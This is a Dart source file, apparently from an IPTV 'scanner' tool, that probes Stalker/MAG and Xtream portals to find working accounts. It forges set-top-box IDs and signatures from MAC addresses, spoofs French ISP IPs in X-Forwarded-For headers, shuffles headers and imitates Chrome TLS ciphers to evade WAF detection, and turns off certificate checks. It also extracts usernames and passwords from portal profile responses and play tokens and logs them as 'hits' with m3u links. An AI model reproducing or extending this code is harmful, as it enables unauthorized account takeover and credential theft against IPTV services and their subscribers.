    if (_dnsCache.containsKey(hostname)) return _dnsCache[hostname];
    try {
      final addrs = await InternetAddress.lookup(hostname).timeout(const Duration(seconds: 3));
      if (addrs.isNotEmpty) {
        _dnsCache[hostname] = addrs.first.address;
        return addrs.first.address;
      }
    } catch (_) {}
    return null;
  }

  /// TCP pre-check : vérifie que le serveur est joignable en <3s avant de
  /// lancer le handshake complet (économise 10-20s sur les serveurs morts).
  Future<bool> _tcpPreCheck(String host, int port) async {
    try {
      final ip = await _resolveHost(host);
      if (ip == null) return false;
      final sock = await Socket.connect(ip, port, timeout: const Duration(seconds: 3));
      sock.destroy();
      return true;
    } catch (_) {
      return false;
    }
  }

  /// Extrait host et port depuis une URL.
  (String, int) _hostPortFromUrl(String url) {
    final uri = Uri.parse(url);
    final port = uri.hasPort ? uri.port : (uri.scheme == 'https' ? 443 : 80);
    return (uri.host, port);
  }

  Dio _getDio(Map<String, String>? proxy) {
    // v6.9.43 — Timeouts repensés pour le mode extrême + proxys :
    //   Avant, extrême forçait 3 s CONNECT et 3 s RECEIVE même via proxy, mais
    //   un proxy gratuit met 2-5 s rien que pour le CONNECT → tous les combos
    //   partaient en T/O et la bannière « IP grillée » s'affichait alors que
    //   c'était le timeout qui était trop court.
    //
    //   Sans proxy : extrême=3s (IP directe, latence réseau nulle, OK)
    //   Avec proxy : extrême=8s connect / 10s receive (compromis rapide mais
    //                réaliste pour proxys gratuits), normal=networkTimeoutSec
    //                (8-30 s, défaut 12) connect / max(25, networkTimeoutSec)
    //                receive.
    final connectSec = proxy != null
        ? (extremeMode ? 8 : networkTimeoutSec.clamp(8, 30).toInt())
        : _baseConnectTimeout;
    final receiveSec = proxy != null
        ? (extremeMode ? 10 : max(25, networkTimeoutSec))
        : _baseReceiveTimeout;
    final dio = Dio(BaseOptions(
      connectTimeout: Duration(seconds: connectSec),
      receiveTimeout: Duration(seconds: receiveSec),
      responseType: ResponseType.plain,
      validateStatus: (status) => status != null && status < 600,
    ));

    dio.interceptors.add(InterceptorsWrapper(
      onResponse: (resp, handler) {
        final data = resp.data;
        if (data is String) {
          _totalBytesDownloaded += data.length;
        } else if (data is List) {
          _totalBytesDownloaded += data.length;
        }
        handler.next(resp);
      },
    ));

    dio.httpClientAdapter = IOHttpClientAdapter(
      createHttpClient: () {
        final client = HttpClient();
        client.badCertificateCallback = (cert, host, port) => true;
        if (proxy != null && proxy.containsKey('http')) {
          final pp = _parseProxy(proxy['http']);
          if (pp != null) {
            // SOCKS5 : Dart HttpClient supporte nativement "SOCKS5 host:port"
            final proxyType = pp.isSocks5 ? 'SOCKS5' : 'PROXY';
            client.findProxy = (uri) => '$proxyType ${pp.host}:${pp.port}';
            if (pp.user != null && pp.pass != null) {
              client.addProxyCredentials(
                pp.host, pp.port, '',
                HttpClientBasicCredentials(pp.user!, pp.pass!),
              );
            }
          }
        }
        return client;
      },
    );
    return dio;
  }

  /// Analyse une ligne de proxy dans l'un des formats courants :
  ///   host:port
  ///   host:port:user:pass
  ///   user:pass@host:port
  ///   http(s)://... | socks4:// | socks5://  (schema optionnel)
  ({String host, int port, String? user, String? pass, bool isSocks5})? _parseProxy(String? raw) {
    if (raw == null || raw.trim().isEmpty) return null;
    final isSocks5 = raw.trim().startsWith('socks5://');
    final isSocks4 = raw.trim().startsWith('socks4://');
    var p = raw.trim().replaceFirst(RegExp(r'^(https?|socks[45])://'), '');

    String? user, pass;
    String hostPort;

    if (p.contains('@')) {
      // user:pass@host:port
      final at = p.split('@');
      final cred = at[0].split(':');
      if (cred.length >= 2) {
        user = cred[0];
        pass = cred.sublist(1).join(':');
      }
      hostPort = at.sublist(1).join('@');
    } else {
      final parts = p.split(':');
      if (parts.length >= 4) {
        // host:port:user:pass
        hostPort = '${parts[0]}:${parts[1]}';
        user = parts[2];
        pass = parts.sublist(3).join(':');
      } else {
        // host:port
        hostPort = p;
      }
    }

    final hp = hostPort.split(':');
    if (hp.length < 2) return null;
    final host = hp[0];
    final port = int.tryParse(hp[1]) ?? 0;
    if (host.isEmpty || port == 0) return null;
    return (host: host, port: port, user: user, pass: pass, isSocks5: isSocks5 || isSocks4);
  }

  /// Construit l'URL de proxy attendue par flutter_curl / curl.exe
  /// (socks5://host:port pour SOCKS5, http://host:port sinon).
  String? _proxyUrlForCurl(String? raw) {
    final pp = _parseProxy(raw);
    if (pp == null) return null;
    final scheme = pp.isSocks5 ? 'socks5' : 'http';
    if (pp.user != null && pp.pass != null) {
      final u = Uri.encodeComponent(pp.user!);
      final pw = Uri.encodeComponent(pp.pass!);
      return '$scheme://$u:$pw@${pp.host}:${pp.port}';
    }
    return '$scheme://${pp.host}:${pp.port}';
  }

  void _noteSlow(bool wasSlow) {
    if (wasSlow) {
      _slowCount = min(_slowCount + 1, 20);
    } else {
      _slowCount = max(_slowCount - 1, 0);
    }
  }

  int _adaptiveTimeout(int base) {
    if (_slowCount > 5) return max(base, 12);
    if (_slowCount > 2) return max(base, 9);
    return base;
  }

  /// Sonde légère (5 s max) : teste si un serveur Xtream est réactif.
  /// Retourne 1.0 (réactif), 0.5 (rate-limit), 0.0 (injoignable).
  Future<double> probeServer(String server, {Map<String, String>? proxy}) async {
    final dio = _getDio(proxy);
    var base = server.trimRight().replaceAll(RegExp(r'/+$'), '');
    if (base.endsWith('/c')) base = base.substring(0, base.length - 2);
    if (!base.startsWith('http')) base = 'http://$base';
    final url = '$base/player_api.php?username=probe&password=probe';
    final headers = {'User-Agent': _randomUa(_xtreamUserAgents), 'Accept': '*/*'};
    try {
      const t = Duration(seconds: 5);
      dio.options.connectTimeout = t;
      dio.options.receiveTimeout = t;
      final resp = await dio.get(url, options: Options(headers: headers));
      final code = resp.statusCode ?? 0;
      if (code == 200 || code == 401 || code == 403 || code == 404 || code == 512) return 1.0;
      if (code == 429 || code == 503 || code == 430) return 0.5;
      return 0.3;
    } catch (_) {
      return 0.0;
    }
  }

  /// Détecte le pays d'un serveur IPTV via ip-api.com (best-effort, 3 s max).
  /// Retourne "🇫🇷 FR", "🇬🇧 GB", etc., ou "" si indisponible.
  static const _countryFlags = {
    'FR': '🇫🇷', 'US': '🇺🇸', 'GB': '🇬🇧', 'DE': '🇩🇪', 'IT': '🇮🇹', 'ES': '🇪🇸',
    'NL': '🇳🇱', 'BE': '🇧🇪', 'CH': '🇨🇭', 'AT': '🇦🇹', 'PT': '🇵🇹', 'PL': '🇵🇱',
    'RU': '🇷🇺', 'UA': '🇺🇦', 'TR': '🇹🇷', 'GR': '🇬🇷', 'RO': '🇷🇴', 'CZ': '🇨🇿',
    'AE': '🇦🇪', 'SA': '🇸🇦', 'EG': '🇪🇬', 'MA': '🇲🇦', 'DZ': '🇩🇿', 'TN': '🇹🇳',
    'CA': '🇨🇦', 'AU': '🇦🇺', 'SE': '🇸🇪', 'NO': '🇳🇴', 'DK': '🇩🇰', 'FI': '🇫🇮',
  };

  static const _tldFlags = {
    '.fr': '🇫🇷 FR', '.de': '🇩🇪 DE', '.uk': '🇬🇧 GB', '.co.uk': '🇬🇧 GB',
    '.it': '🇮🇹 IT', '.es': '🇪🇸 ES', '.nl': '🇳🇱 NL', '.be': '🇧🇪 BE',
    '.ae': '🇦🇪 AE', '.sa': '🇸🇦 SA', '.ma': '🇲🇦 MA', '.dz': '🇩🇿 DZ',
    '.pt': '🇵🇹 PT', '.ca': '🇨🇦 CA', '.au': '🇦🇺 AU',
  };

  Future<String> getCountryFromServer(String serverUrl) async {
    try {
      final host = Uri.parse(serverUrl).host;
      if (host.isEmpty) return '';

      // Fallback rapide par TLD avant la requête réseau
      final lower = serverUrl.toLowerCase();
      for (final entry in _tldFlags.entries) {
        if (lower.contains(entry.key)) return entry.value;
      }

      final dio = _getDio(null);
      dio.options.connectTimeout = const Duration(seconds: 3);
      dio.options.receiveTimeout = const Duration(seconds: 3);
      final resp = await dio.get('http://ip-api.com/json/$host?fields=countryCode');
      if (resp.statusCode == 200) {
        dynamic data;
        try { data = resp.data is Map ? resp.data : jsonDecode(resp.data.toString()); } catch (_) {}
        final cc = (data is Map ? data['countryCode']?.toString() : null) ?? '';
        if (cc.length == 2) {
          final flag = _countryFlags[cc] ?? '🌐';
          return '$flag $cc';
        }
      }
    } catch (_) {}
    return '';
  }

  /// Fallback synchrone pays via TLD uniquement (pas d'appel réseau).
  /// Utilisé en mode proxy où ip-api.com retournerait l'IP du proxy, pas du serveur.
  String _countryFromTld(String serverUrl) {
    final lower = serverUrl.toLowerCase();
    for (final entry in _tldFlags.entries) {
      if (lower.contains(entry.key)) return entry.value;
    }
    return '';
  }

  /// Convertit l'endpoint interne trouvé par le scanner en URL propre pour boîtier MAG.
  /// Ex: /c/portal.php → /c/   |   /stalker_portal/server/load.php → /stalker_portal/c/
  /// Raison du dernier rattrapage Xtream (champ conservé pour les diagnostics
  /// debug — les `print` l'écrivent mais plus aucun code UI ne l'affiche).
  /// Ex: 'profile_403', 'no_creds', 'player_api_403', 'inactive:expired'
  // ignore: unused_field
  String _lastRattrapageReason = '';

  /// Essaie de récupérer un play_token / login / password via get_profile
  /// en variant le X-User-Agent (certains portails ne donnent les creds qu'à
  /// des UAs spécifiques). Retourne (user, pass, bodyLen) ou (null, null, len).
  Future<(String?, String?, int)> _probeGetProfileForCreds(
    String hostEndpoint,
    Map<String, String> baseHeaders,
    Map<String, String>? proxy,
  ) async {
    // Variantes X-User-Agent : certains portails Figaro-style exigent le format court.
    final uaVariants = [
      'Model: MAG254; Link: Ethernet',  // notre défaut
      'MAG254 Ethernet',                 // format court du collègue
      'Model: MAG250; Link: WiFi',
      'MAG322 Ethernet',
    ];
    int maxLen = 0;
    for (final ua in uaVariants) {
      final headers = Map<String, String>.from(baseHeaders)..['X-User-Agent'] = ua;
      final (body, st) = await _getWithCurl(
          '$hostEndpoint?type=stb&action=get_profile&JsHttpRequest=1-xml',
          headers, proxy: proxy)
          .timeout(const Duration(seconds: 6), onTimeout: () => (null, null));
      if (st != 200 || body == null) continue;
      if (body.length > maxLen) maxLen = body.length;
      String? u, p;
      try {
        final j = jsonDecode(body);
        final js = j is Map ? (j['js'] ?? j) : null;
        if (js is Map) {
          for (final uk in ['login', 'username', 'user', 'xtream_login', 'api_login']) {
            final v = (js[uk] ?? '').toString().trim();
            if (v.isNotEmpty && v != 'null' && v != '0') { u = v; break; }
          }
          for (final pk in ['password', 'pass', 'passwd', 'xtream_password', 'api_password']) {
            final v = (js[pk] ?? '').toString().trim();
            if (v.isNotEmpty && v != 'null' && v != '0') { p = v; break; }
          }
          if (u == null || p == null) {
            final pt = (js['play_token'] ?? '').toString();
            if (pt.isNotEmpty) {
              final m = RegExp(r':\d+/([^/]+)/([^/]+)/\d+').firstMatch(pt);
              if (m != null) { u ??= m.group(1); p ??= m.group(2); }
            }
          }
        }
      } catch (_) {}
      if (u != null && p != null) {
        print('[SHAMMA] creds trouvés via UA="$ua"');
        return (u, p, maxLen);
      }
    }
    return (null, null, maxLen);
  }

  /// Rattrapage Xtream pour portails MAG-façade (Figaro, panel-infinity, 301701.xyz).
  /// Extrait user/pass via get_profile Bare (play_token / password / login)
  /// et valide via player_api.php. Retourne un hit XTREAM_BACKED si OK, sinon null.
  Future<Map<String, dynamic>?> _tryXtreamRattrapage(
    String hostEndpoint,
    Map<String, String> stbHeaders,
    Map<String, String>? proxy,
    String portalBase,
    String macDecode,
    String? successMethod,
    String? successModel,
    Map<String, String> ids,
    String? token,
  ) async {
    _lastRattrapageReason = '';
    try {
      // 1. Essayer 4 variantes de UA en parallèle pour attraper les creds
      final (xtUserProbe, xtPassProbe, bodyLen) = await _probeGetProfileForCreds(
          hostEndpoint, stbHeaders, proxy);
      String? xtUser = xtUserProbe;
      String? xtPass = xtPassProbe;

      // Faux "if" pour conserver la structure ci-dessous
      final bareBody = xtUser != null ? '{}' : null;
      final bareSt = 200;
      if (bareSt == 403) {
        _lastRattrapageReason = 'profile_waf';
        return null;
      }
      if (xtUser == null && bodyLen == 0) {
        _lastRattrapageReason = 'profile_blocked';
        return null;
      }
      if (bareSt == 200 && bareBody != null) {
        try {
          final j = jsonDecode(bareBody);
          final js = j is Map ? (j['js'] ?? j) : null;
          if (js is Map) {
            for (final uk in ['login', 'username', 'user', 'xtream_login', 'api_login']) {
              final v = (js[uk] ?? '').toString().trim();
              if (v.isNotEmpty && v != 'null' && v != '0') { xtUser = v; break; }
            }
            for (final pk in ['password', 'pass', 'passwd', 'xtream_password', 'api_password']) {
              final v = (js[pk] ?? '').toString().trim();
              if (v.isNotEmpty && v != 'null' && v != '0') { xtPass = v; break; }
            }
            // Figaro-style : play_token au format "XXX:TS:.domain:80/USER/PASS/channel_id"
            if (xtUser == null || xtPass == null) {
              final pt = (js['play_token'] ?? '').toString();
              if (pt.isNotEmpty) {
                final m = RegExp(r':\d+/([^/]+)/([^/]+)/\d+').firstMatch(pt);
                if (m != null) {
                  xtUser ??= m.group(1);
                  xtPass ??= m.group(2);
                  print('[SHAMMA] creds via play_token: user=$xtUser pass=$xtPass');
                }
              }
            }
          }
        } catch (_) {}
      }

      // 2. Si rien, essayer get_main_info / get_account_info
      if (xtUser == null || xtPass == null) {
        for (final endpoint in ['get_main_info', 'get_account_info']) {
          final (b, st) = await _getWithCurl(
              '$hostEndpoint?type=account_info&action=$endpoint&JsHttpRequest=1-xml',
              stbHeaders, proxy: proxy)
              .timeout(const Duration(seconds: 6), onTimeout: () => (null, null));
          if (st != 200 || b == null) continue;
          try {
            final j = jsonDecode(b);
            final js = j is Map ? (j['js'] ?? j) : null;
            if (js is Map) {
              for (final uk in ['login', 'username', 'user', 'xtream_login']) {
                final v = (js[uk] ?? '').toString().trim();
                if (v.isNotEmpty && v != 'null') xtUser ??= v;
              }
              for (final pk in ['password', 'pass', 'xtream_password']) {
                final v = (js[pk] ?? '').toString().trim();
                if (v.isNotEmpty && v != 'null') xtPass ??= v;
              }
            }
          } catch (_) {}
          if (xtUser != null && xtPass != null) break;
        }
      }

      if (xtUser == null || xtPass == null) {
        // len très petit = honeypot anti-scanner (Figaro envoie 1-3 bytes aux IPs suspectes)
        if (bodyLen <= 5) {
          _lastRattrapageReason = 'honeypot_anti_vpn[len=$bodyLen]';
          print('[SHAMMA] rattrapage: honeypot anti-VPN (reply=$bodyLen bytes)');
        } else {
          _lastRattrapageReason = 'no_creds[len=$bodyLen]';
          print('[SHAMMA] rattrapage: pas de creds Xtream (profile bodyLen=$bodyLen)');
        }
        return null;
      }

      // 3. Valider via player_api.php
      print('[SHAMMA] $macDecode : rattrapage Xtream user=$xtUser pass=$xtPass');
      final uri = Uri.parse(portalBase);
      final xbase = '${uri.scheme}://${uri.authority}';
      final xUrl = '$xbase/player_api.php?username=$xtUser&password=$xtPass';
      final (xBody, xSt) = await _getWithCurl(xUrl, {'User-Agent': 'Mozilla/5.0'},
          proxy: proxy).timeout(Duration(seconds: proxy != null ? 20 : 12), onTimeout: () => (null, null));
      if (xSt == 403 || (xBody != null && xBody.toLowerCase().contains('proxy-v8-pro'))) {
        _lastRattrapageReason = 'player_api_waf';
        return null;
      }
      if (xSt != 200 || xBody == null) {
        _lastRattrapageReason = 'player_api_${xSt ?? "null"}';
        print('[SHAMMA] player_api HTTP $xSt');
        return null;
      }
      try {
        final xj = jsonDecode(xBody) as Map<String, dynamic>;
        final ui = (xj['user_info'] as Map<String, dynamic>?) ?? {};
        final status = (ui['status'] ?? '').toString().toLowerCase();
        final authOk = (ui['auth']?.toString() ?? '') == '1';
        final (xExp, _) = _parseXtreamExpiry(ui['exp_date']);
        final okStatus = status == 'active' || status == 'trial' || (authOk && status.isEmpty);
        if (okStatus && xExp != 'expired') {
          print('[SHAMMA] $macDecode : >>> HIT XTREAM RATTRAPÉ <<< exp=$xExp status=$status');
          final maxCons = ui['max_connections']?.toString() ?? '1';
          final activeCons = ui['active_cons']?.toString() ?? '0';
          final m3u = '$xbase/get.php?username=$xtUser&password=$xtPass&type=m3u';
          return {
            'valid': true, 'type': 'mag', 'subtype': 'mag_to_xtream',
            'mac': macDecode, 'host': hostEndpoint,
            'portal_url': _derivePortalUrl(hostEndpoint),
            'user': xtUser, 'pass': xtPass, 'm3u': m3u,
            'exp': xExp, 'max_cons': maxCons, 'active_cons': activeCons,
            'live': 0, 'vod': 0, 'series': 0,
            'hit_type': 'XTREAM_BACKED',
            'responseCode': '200',
            'method_used': successMethod, 'model_used': successModel,
            'device_ids': ids, 'token': token,
          };
        } else {
          _lastRattrapageReason = 'inactif:${status.isEmpty ? "noauth" : status}';
          print('[SHAMMA] rattrapage: status=$status exp=$xExp → inactif');
        }
      } catch (e) { _lastRattrapageReason = 'parse_err'; print('[SHAMMA] player_api parse: $e'); }
    } catch (e) { _lastRattrapageReason = 'exception'; print('[SHAMMA] rattrapage exception: $e'); }
    return null;
  }

  String _derivePortalUrl(String hostEndpoint) {
    try {
      final uri = Uri.parse(hostEndpoint);
      var segs = uri.pathSegments.where((s) => s.isNotEmpty).toList();
      // Retirer le fichier .php terminal
      if (segs.isNotEmpty && segs.last.endsWith('.php')) segs = segs.sublist(0, segs.length - 1);
      // 'server' → remplacer par 'c' (server/load.php vit dans le même dossier que c/)
      if (segs.isNotEmpty && segs.last == 'server') segs[segs.length - 1] = 'c';
      final path = segs.isEmpty ? '/' : '/${segs.join('/')}/';
      // Construction manuelle : Uri.replace(query:'', fragment:'') laisse `?#` traîner
      final host = uri.hasPort ? '${uri.host}:${uri.port}' : uri.host;
      return '${uri.scheme}://$host$path';
    } catch (_) {
      return hostEndpoint;
    }
  }

  /// Réordonne les combos : mots-clés FR/BE d'abord, credentiels par défaut en dernier.
  static List<String> prioritizeCombos(List<String> combos) {
    final frRe = RegExp(
      r'\b(fr|france|paris|lyon|marseille|bordeaux|nice|toulouse|nantes|be|belge|belgium|bruges|liege|bruxelles)\b',
      caseSensitive: false);
    final defaultRe = RegExp(
      r'^(admin:admin|test:test|1234:1234|user:user|guest:guest|admin:1234|root:root)$',
      caseSensitive: false);
    final high = <String>[], mid = <String>[], low = <String>[];
    for (final c in combos) {
      final t = c.trim();
      if (defaultRe.hasMatch(t)) {
        low.add(c);
      } else if (frRe.hasMatch(t.toLowerCase())) {
        high.add(c);
      } else {
        mid.add(c);
      }
    }
    return [...high, ...mid, ...low];
  }

  String _randomUa(List<String> pool) => pool[_rnd.nextInt(pool.length)];
  String _randomTz() => _stbTimezones[_rnd.nextInt(_stbTimezones.length)];

  /// Génère une IP aléatoire dans les plages des FAI français (Orange/SFR/Bouygues).
  /// Utilisée dans X-Forwarded-For / X-Real-IP pour paraître comme une box française.
  String _spoofFrenchIp() {
    // Plages Orange, SFR, Bouygues, Free (routables, non-datacenters)
    const ranges = [
      [2,8,0,0,16],[2,9,0,0,17],[2,10,0,0,16],[2,11,0,0,17],
      [2,12,0,0,17],[2,13,0,0,17],[2,14,0,0,16],[2,15,0,0,16],
      [62,160,0,0,16],[62,161,0,0,16],[80,8,192,0,18],
      [80,9,0,0,17],[80,12,0,0,16],[86,234,0,0,16],
      [90,34,0,0,16],[90,76,0,0,16],[92,184,0,0,16],
      [193,250,0,0,16],[194,206,0,0,16],[217,108,0,0,16],
      [77,136,0,0,16],[77,154,0,0,16],[80,124,0,0,15],
      [88,136,0,0,14],[92,90,0,0,16],[109,0,0,0,16],
      [5,48,0,0,14],[31,32,0,0,13],[62,34,0,0,15],
      [80,214,0,0,17],[80,215,0,0,16],[87,88,0,0,14],
      [89,80,0,0,12],[94,238,0,0,15],[176,128,0,0,13],
    ];
    final r = ranges[_rnd.nextInt(ranges.length)];
    final a = r[0]; final b = r[1]; final c = r[2]; final d = r[3]; final bits = r[4];
    final mask = (0xFFFFFFFF << (32 - bits)) & 0xFFFFFFFF;
    final start = ((a << 24) | (b << 16) | (c << 8) | d) & mask;
    final end = start | (~mask & 0xFFFFFFFF);
    final ipInt = start + _rnd.nextInt(end - start + 1);
    return '${(ipInt >> 24) & 255}.${(ipInt >> 16) & 255}.${(ipInt >> 8) & 255}.${ipInt & 255}';
  }

  // Extrait le modèle MAG de l'UA (ex: "MAG254") pour X-User-Agent
  String _magModelFromUa(String ua) {
    final m = RegExp(r'(MAG\d{2,4}|Formuler\s\S+|Dreamlink\s\S+|BuzzTV\s\S+|Zgemma)', caseSensitive: false).firstMatch(ua);
    return m?.group(1) ?? 'MAG250';
  }

  Future<bool> isServerReachable(String url, {Map<String, String>? proxy}) async {
    final headers = {
      'User-Agent': _randomUa(_magUserAgents),
      'Accept': '*/*',
    };
    // 1) Test via flutter_curl (meme empreinte TLS libcurl que le scan reel),
    //    a travers le proxy si l'utilisateur en a un : beaucoup de portails
    //    IPTV refusent les connexions DIRECTES et ne repondent que via proxy.
    //    On considere le serveur joignable des qu'il renvoie un code HTTP > 0.
    print('[SHAMMA] reachable? test CURL -> $url (proxy=${proxy?['http']})');
    final (_, statusCode) = await _getWithCurl(url, headers, baseTimeout: 12, proxy: proxy);
    print('[SHAMMA] reachable? CURL status = $statusCode');
    if (statusCode != null && statusCode > 0) return true;

    // 2) Repli Dio (avec le meme proxy) au cas ou curl ne donne rien.
    try {
      final dio = _getDio(proxy);
      final response = await dio.get(url, options: Options(headers: headers));
      print('[SHAMMA] reachable? DIO status = ${response.statusCode}');
      return response.statusCode != null && response.statusCode! > 0;
    } catch (e) {
      print('[SHAMMA] reachable? DIO exception = $e');
      return false;
    }
  }

  Map<String, String> _generateIds(String mac) {
    final macClean = mac.toUpperCase().replaceAll('-', ':');
    final sn = md5.convert(utf8.encode(macClean)).toString().toUpperCase();
    final snCut = sn.substring(0, 13);
    final device1 = sha256.convert(utf8.encode(macClean)).toString().toUpperCase();
    final device2 = sha256.convert(utf8.encode(snCut)).toString().toUpperCase();
    // Deux variantes de signature observées sur les portails :
    //   signature      = sha256(snCut + "+" + mac)  ← variante historique Shamma
    //   signature_nop  = sha256(snCut + mac)        ← variante OvAin / moteur FR
    // Certains portails n'acceptent QUE l'une ou l'autre : on envoie la variante
    // OvAin en V1, la variante historique en V1b (fallback).
    final signature = sha256.convert(utf8.encode('$snCut+$macClean')).toString().toUpperCase();
    final signatureNoPlus = sha256.convert(utf8.encode('$snCut$macClean')).toString().toUpperCase();
    final adid = sha1.convert(utf8.encode(macClean)).toString().toUpperCase();

    return {
      'sn': sn, 'sn_cut': snCut, 'device1': device1, 'device2': device2,
      'signature': signature, 'signature_noplus': signatureNoPlus, 'adid': adid,
      'serial_cut': snCut, 'device_id': device1, 'device_id2': device2,
    };
  }

  bool _isValidStalkerMac(String mac) {
    if (mac.isEmpty) return false;
    final m = mac.toUpperCase().replaceAll('-', ':');
    // Accepte tout MAC au format XX:XX:XX:XX:XX:XX (6 octets hexa)
    return RegExp(r'^([0-9A-F]{2}:){5}[0-9A-F]{2}$').hasMatch(m);
  }

  Map<String, String> _getMagHeaders(String hostEndpoint, String serv, String ua, String macDecode, String adid, String token) {
    final tz = _randomTz();
    final model = _magModelFromUa(ua);
    final lang = tz.startsWith('Europe/Paris') || tz.startsWith('Africa/') ? 'fr' :
                 tz.startsWith('Europe/London') ? 'en' :
                 tz.startsWith('Europe/Berlin') ? 'de' :
                 tz.startsWith('Europe/Madrid') ? 'es' :
                 tz.startsWith('Europe/Rome') ? 'it' :
                 tz.startsWith('Europe/') ? 'en' : 'en';
    final spoofIp = _spoofFrenchIp();
    final rnd = Random();
    // Un vrai STB MAG envoie un tirage aléatoire parmi plusieurs modèles de lien (Ethernet / WiFi)
    final link = rnd.nextBool() ? 'Ethernet' : 'WiFi';
    // image_version et serial number approximatifs (observés sur vrais MAG)
    final imgVer = 218 + rnd.nextInt(10);  // 218-227
    final hwVer = 'BCM7362-2.1';
    // L'ordre des headers varie à chaque appel → anti-fingerprint HTTP/TLS basique
    // Map en Dart garde l'ordre d'insertion donc on construit via shuffle
    final headerPairs = <MapEntry<String, String>>[
      MapEntry("User-Agent", ua),
      MapEntry("Host", serv),
      MapEntry("Referer", hostEndpoint),
      MapEntry("Cookie", "mac=$macDecode; stb_lang=$lang; timezone=$tz; debug=1; adid=$adid${token.isNotEmpty ? '; token=$token' : ''}"),
      MapEntry("X-User-Agent", "Model: $model; Link: $link"),
      // Spoof géo léger : X-Forwarded-For / X-Real-IP sont standards et acceptés
      // par les portails qui filtrent le pays.
      MapEntry("X-Forwarded-For", spoofIp),
      MapEntry("X-Real-IP", spoofIp),
      // NB: on N'ENVOIE PLUS True-Client-IP / CF-Connecting-IP / Forwarded /
      // X-Forwarded-Host. Ces en-têtes sont RÉSERVÉS à Cloudflare (CF pose
      // lui-même CF-Connecting-IP) : les falsifier côté client est anormal et
      // déclenche des rejets au bord (ex. erreur 1000 "DNS points to prohibited
      // IP") sur les fronts Cloudflare. Les retirer = on voit enfin les vrais
      // 200/404 du portail au lieu d'une page d'erreur CF.
      MapEntry("X-Requested-With", "XMLHttpRequest"),
      MapEntry("Cache-Control", "no-store, no-cache, must-revalidate"),
      MapEntry("Pragma", "no-cache"),
      MapEntry("Accept", "*/*"),
      MapEntry("Accept-Language", "$lang,en-US;q=0.9,en;q=0.8"),
      MapEntry("Accept-Encoding", "gzip, deflate"),
      MapEntry("Connection", rnd.nextBool() ? "keep-alive" : "close"),
      MapEntry("DNT", "1"),
      // Headers additionnels observés sur vrais MAG Infomir
      MapEntry("X-STB-ID", adid),
      MapEntry("X-STB-Image", 'ImageVersion: $imgVer; HardwareVersion: $hwVer'),
    ];
    if (token.isNotEmpty) {
      headerPairs.add(MapEntry("Authorization", "Bearer $token"));
    }
    // User-Agent + Host + Referer restent en 1er (l'ordre réaliste), on shuffle le reste
    final fixed = headerPairs.take(3).toList();
    final shufflable = headerPairs.skip(3).toList()..shuffle(rnd);
    return Map.fromEntries([...fixed, ...shufflable]);
  }

  /// GET avec retry/backoff sur les codes transitoires (429/5xx) et timeout adaptatif.
  /// Utilise Dio pour les requêtes normales.
  Future<Response?> _getWithRetry(Dio dio, String url, Map<String, String> headers, {int baseTimeout = 10, int maxTry = 3, bool hasProxy = false}) async {
    // Headers navigateur réalistes pour réduire la détection bot
    final enriched = Map<String, String>.from(headers);
    enriched.putIfAbsent('Accept', () => 'text/html,application/xhtml+xml,application/xml;q=0.9,application/json,*/*;q=0.8');
    enriched.putIfAbsent('Accept-Language', () => 'en-US,en;q=0.9,fr;q=0.8');
    enriched.putIfAbsent('Accept-Encoding', () => 'gzip, deflate');
    for (var attempt = 0; attempt < maxTry; attempt++) {
      final t = Duration(seconds: _adaptiveTimeout(baseTimeout));
      dio.options.connectTimeout = t;
      dio.options.receiveTimeout = t;
      try {
        final resp = await dio.get(url, options: Options(headers: enriched, followRedirects: true));
        if (resp.statusCode != null && _retryCodes.contains(resp.statusCode)) {
          _noteSlow(true);
          if (attempt < maxTry - 1) {
            // En mode proxy, l'IP change à chaque requête → le délai anti-ban est inutile.
            if (!hasProxy) await Future.delayed(const Duration(milliseconds: 400));
            continue;
          }
          return resp;
        }
        _noteSlow(false);
        return resp;
      } on DioException catch (e) {
        final transient = e.type == DioExceptionType.connectionTimeout ||
            e.type == DioExceptionType.receiveTimeout ||
            e.type == DioExceptionType.connectionError;
        _noteSlow(true);
        if (transient && attempt < maxTry - 1) {
          if (!hasProxy) await Future.delayed(const Duration(milliseconds: 400));
          continue;
        }
        return null;
      } catch (_) {
        return null;
      }
    }
    return null;
  }

  // Client flutter_curl partagé (empreinte TLS libcurl = identique à Python/requests).
  // Initialisé une seule fois ; gère les requêtes concurrentes du scan.
  Client? _curlClient;
  Future<Client>? _curlInit;

  // flutter_curl n'a pas d'implémentation native sur Windows/Linux/macOS desktop
  static bool get _curlSupported => Platform.isAndroid || Platform.isIOS;

  // Cache : curl.exe est-il disponible sur ce Desktop ?
  static bool? _curlExeAvailable;

  Future<Client> _getCurl() {
    if (_curlClient != null) return Future.value(_curlClient!);
    return _curlInit ??= () async {
      final c = Client(verifySSL: false);
      await c.init();
      _curlClient = c;
      return c;
    }();
  }

  /// GET via curl.exe (Windows/Linux/macOS natif) — même fingerprint TLS libcurl qu'Android.
  /// Windows 10/11 embarque curl.exe dans System32.
  Future<(String?, int?)> _getWithCurlExe(String url, Map<String, String> headers,
      {int baseTimeout = 10, Map<String, String>? proxy}) async {
    try {
      final t = _adaptiveTimeout(baseTimeout);
      // Headers navigateur réalistes pour réduire la détection bot
      final enriched = Map<String, String>.from(headers);
      enriched.putIfAbsent('Accept', () => 'text/html,application/xhtml+xml,application/xml;q=0.9,application/json,*/*;q=0.8');
      enriched.putIfAbsent('Accept-Language', () => 'en-US,en;q=0.9,fr;q=0.8');
      enriched.putIfAbsent('Accept-Encoding', () => 'gzip, deflate, br');
      // TLS impersonation : imiter un vrai navigateur embarqué pour passer les WAF.
      // Chrome/Firefox ciphers suite + TLS 1.3 + ALPN h2/http1.1 + ordre réaliste.
      // Cassent la détection JA3 basique de Cloudflare/Imperva.
      // Chrome ciphers (TLS 1.3 + TLS 1.2 modernes dans l'ordre Chrome).
      const chromeCiphers =
          'TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:'
          'ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:'
          'ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:'
          'ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:'
          'ECDHE-RSA-AES128-SHA:ECDHE-RSA-AES256-SHA:'
          'AES128-GCM-SHA256:AES256-GCM-SHA384:AES128-SHA:AES256-SHA';
      final args = <String>[
        '-s', '-k',
        '--compressed',
        '--max-time', '$t',
        '--connect-timeout', '${(t / 2).ceil()}',
        // Force IPv4/IPv6 selon le réglage utilisateur
        if (forceIpVersion == 4) '-4',
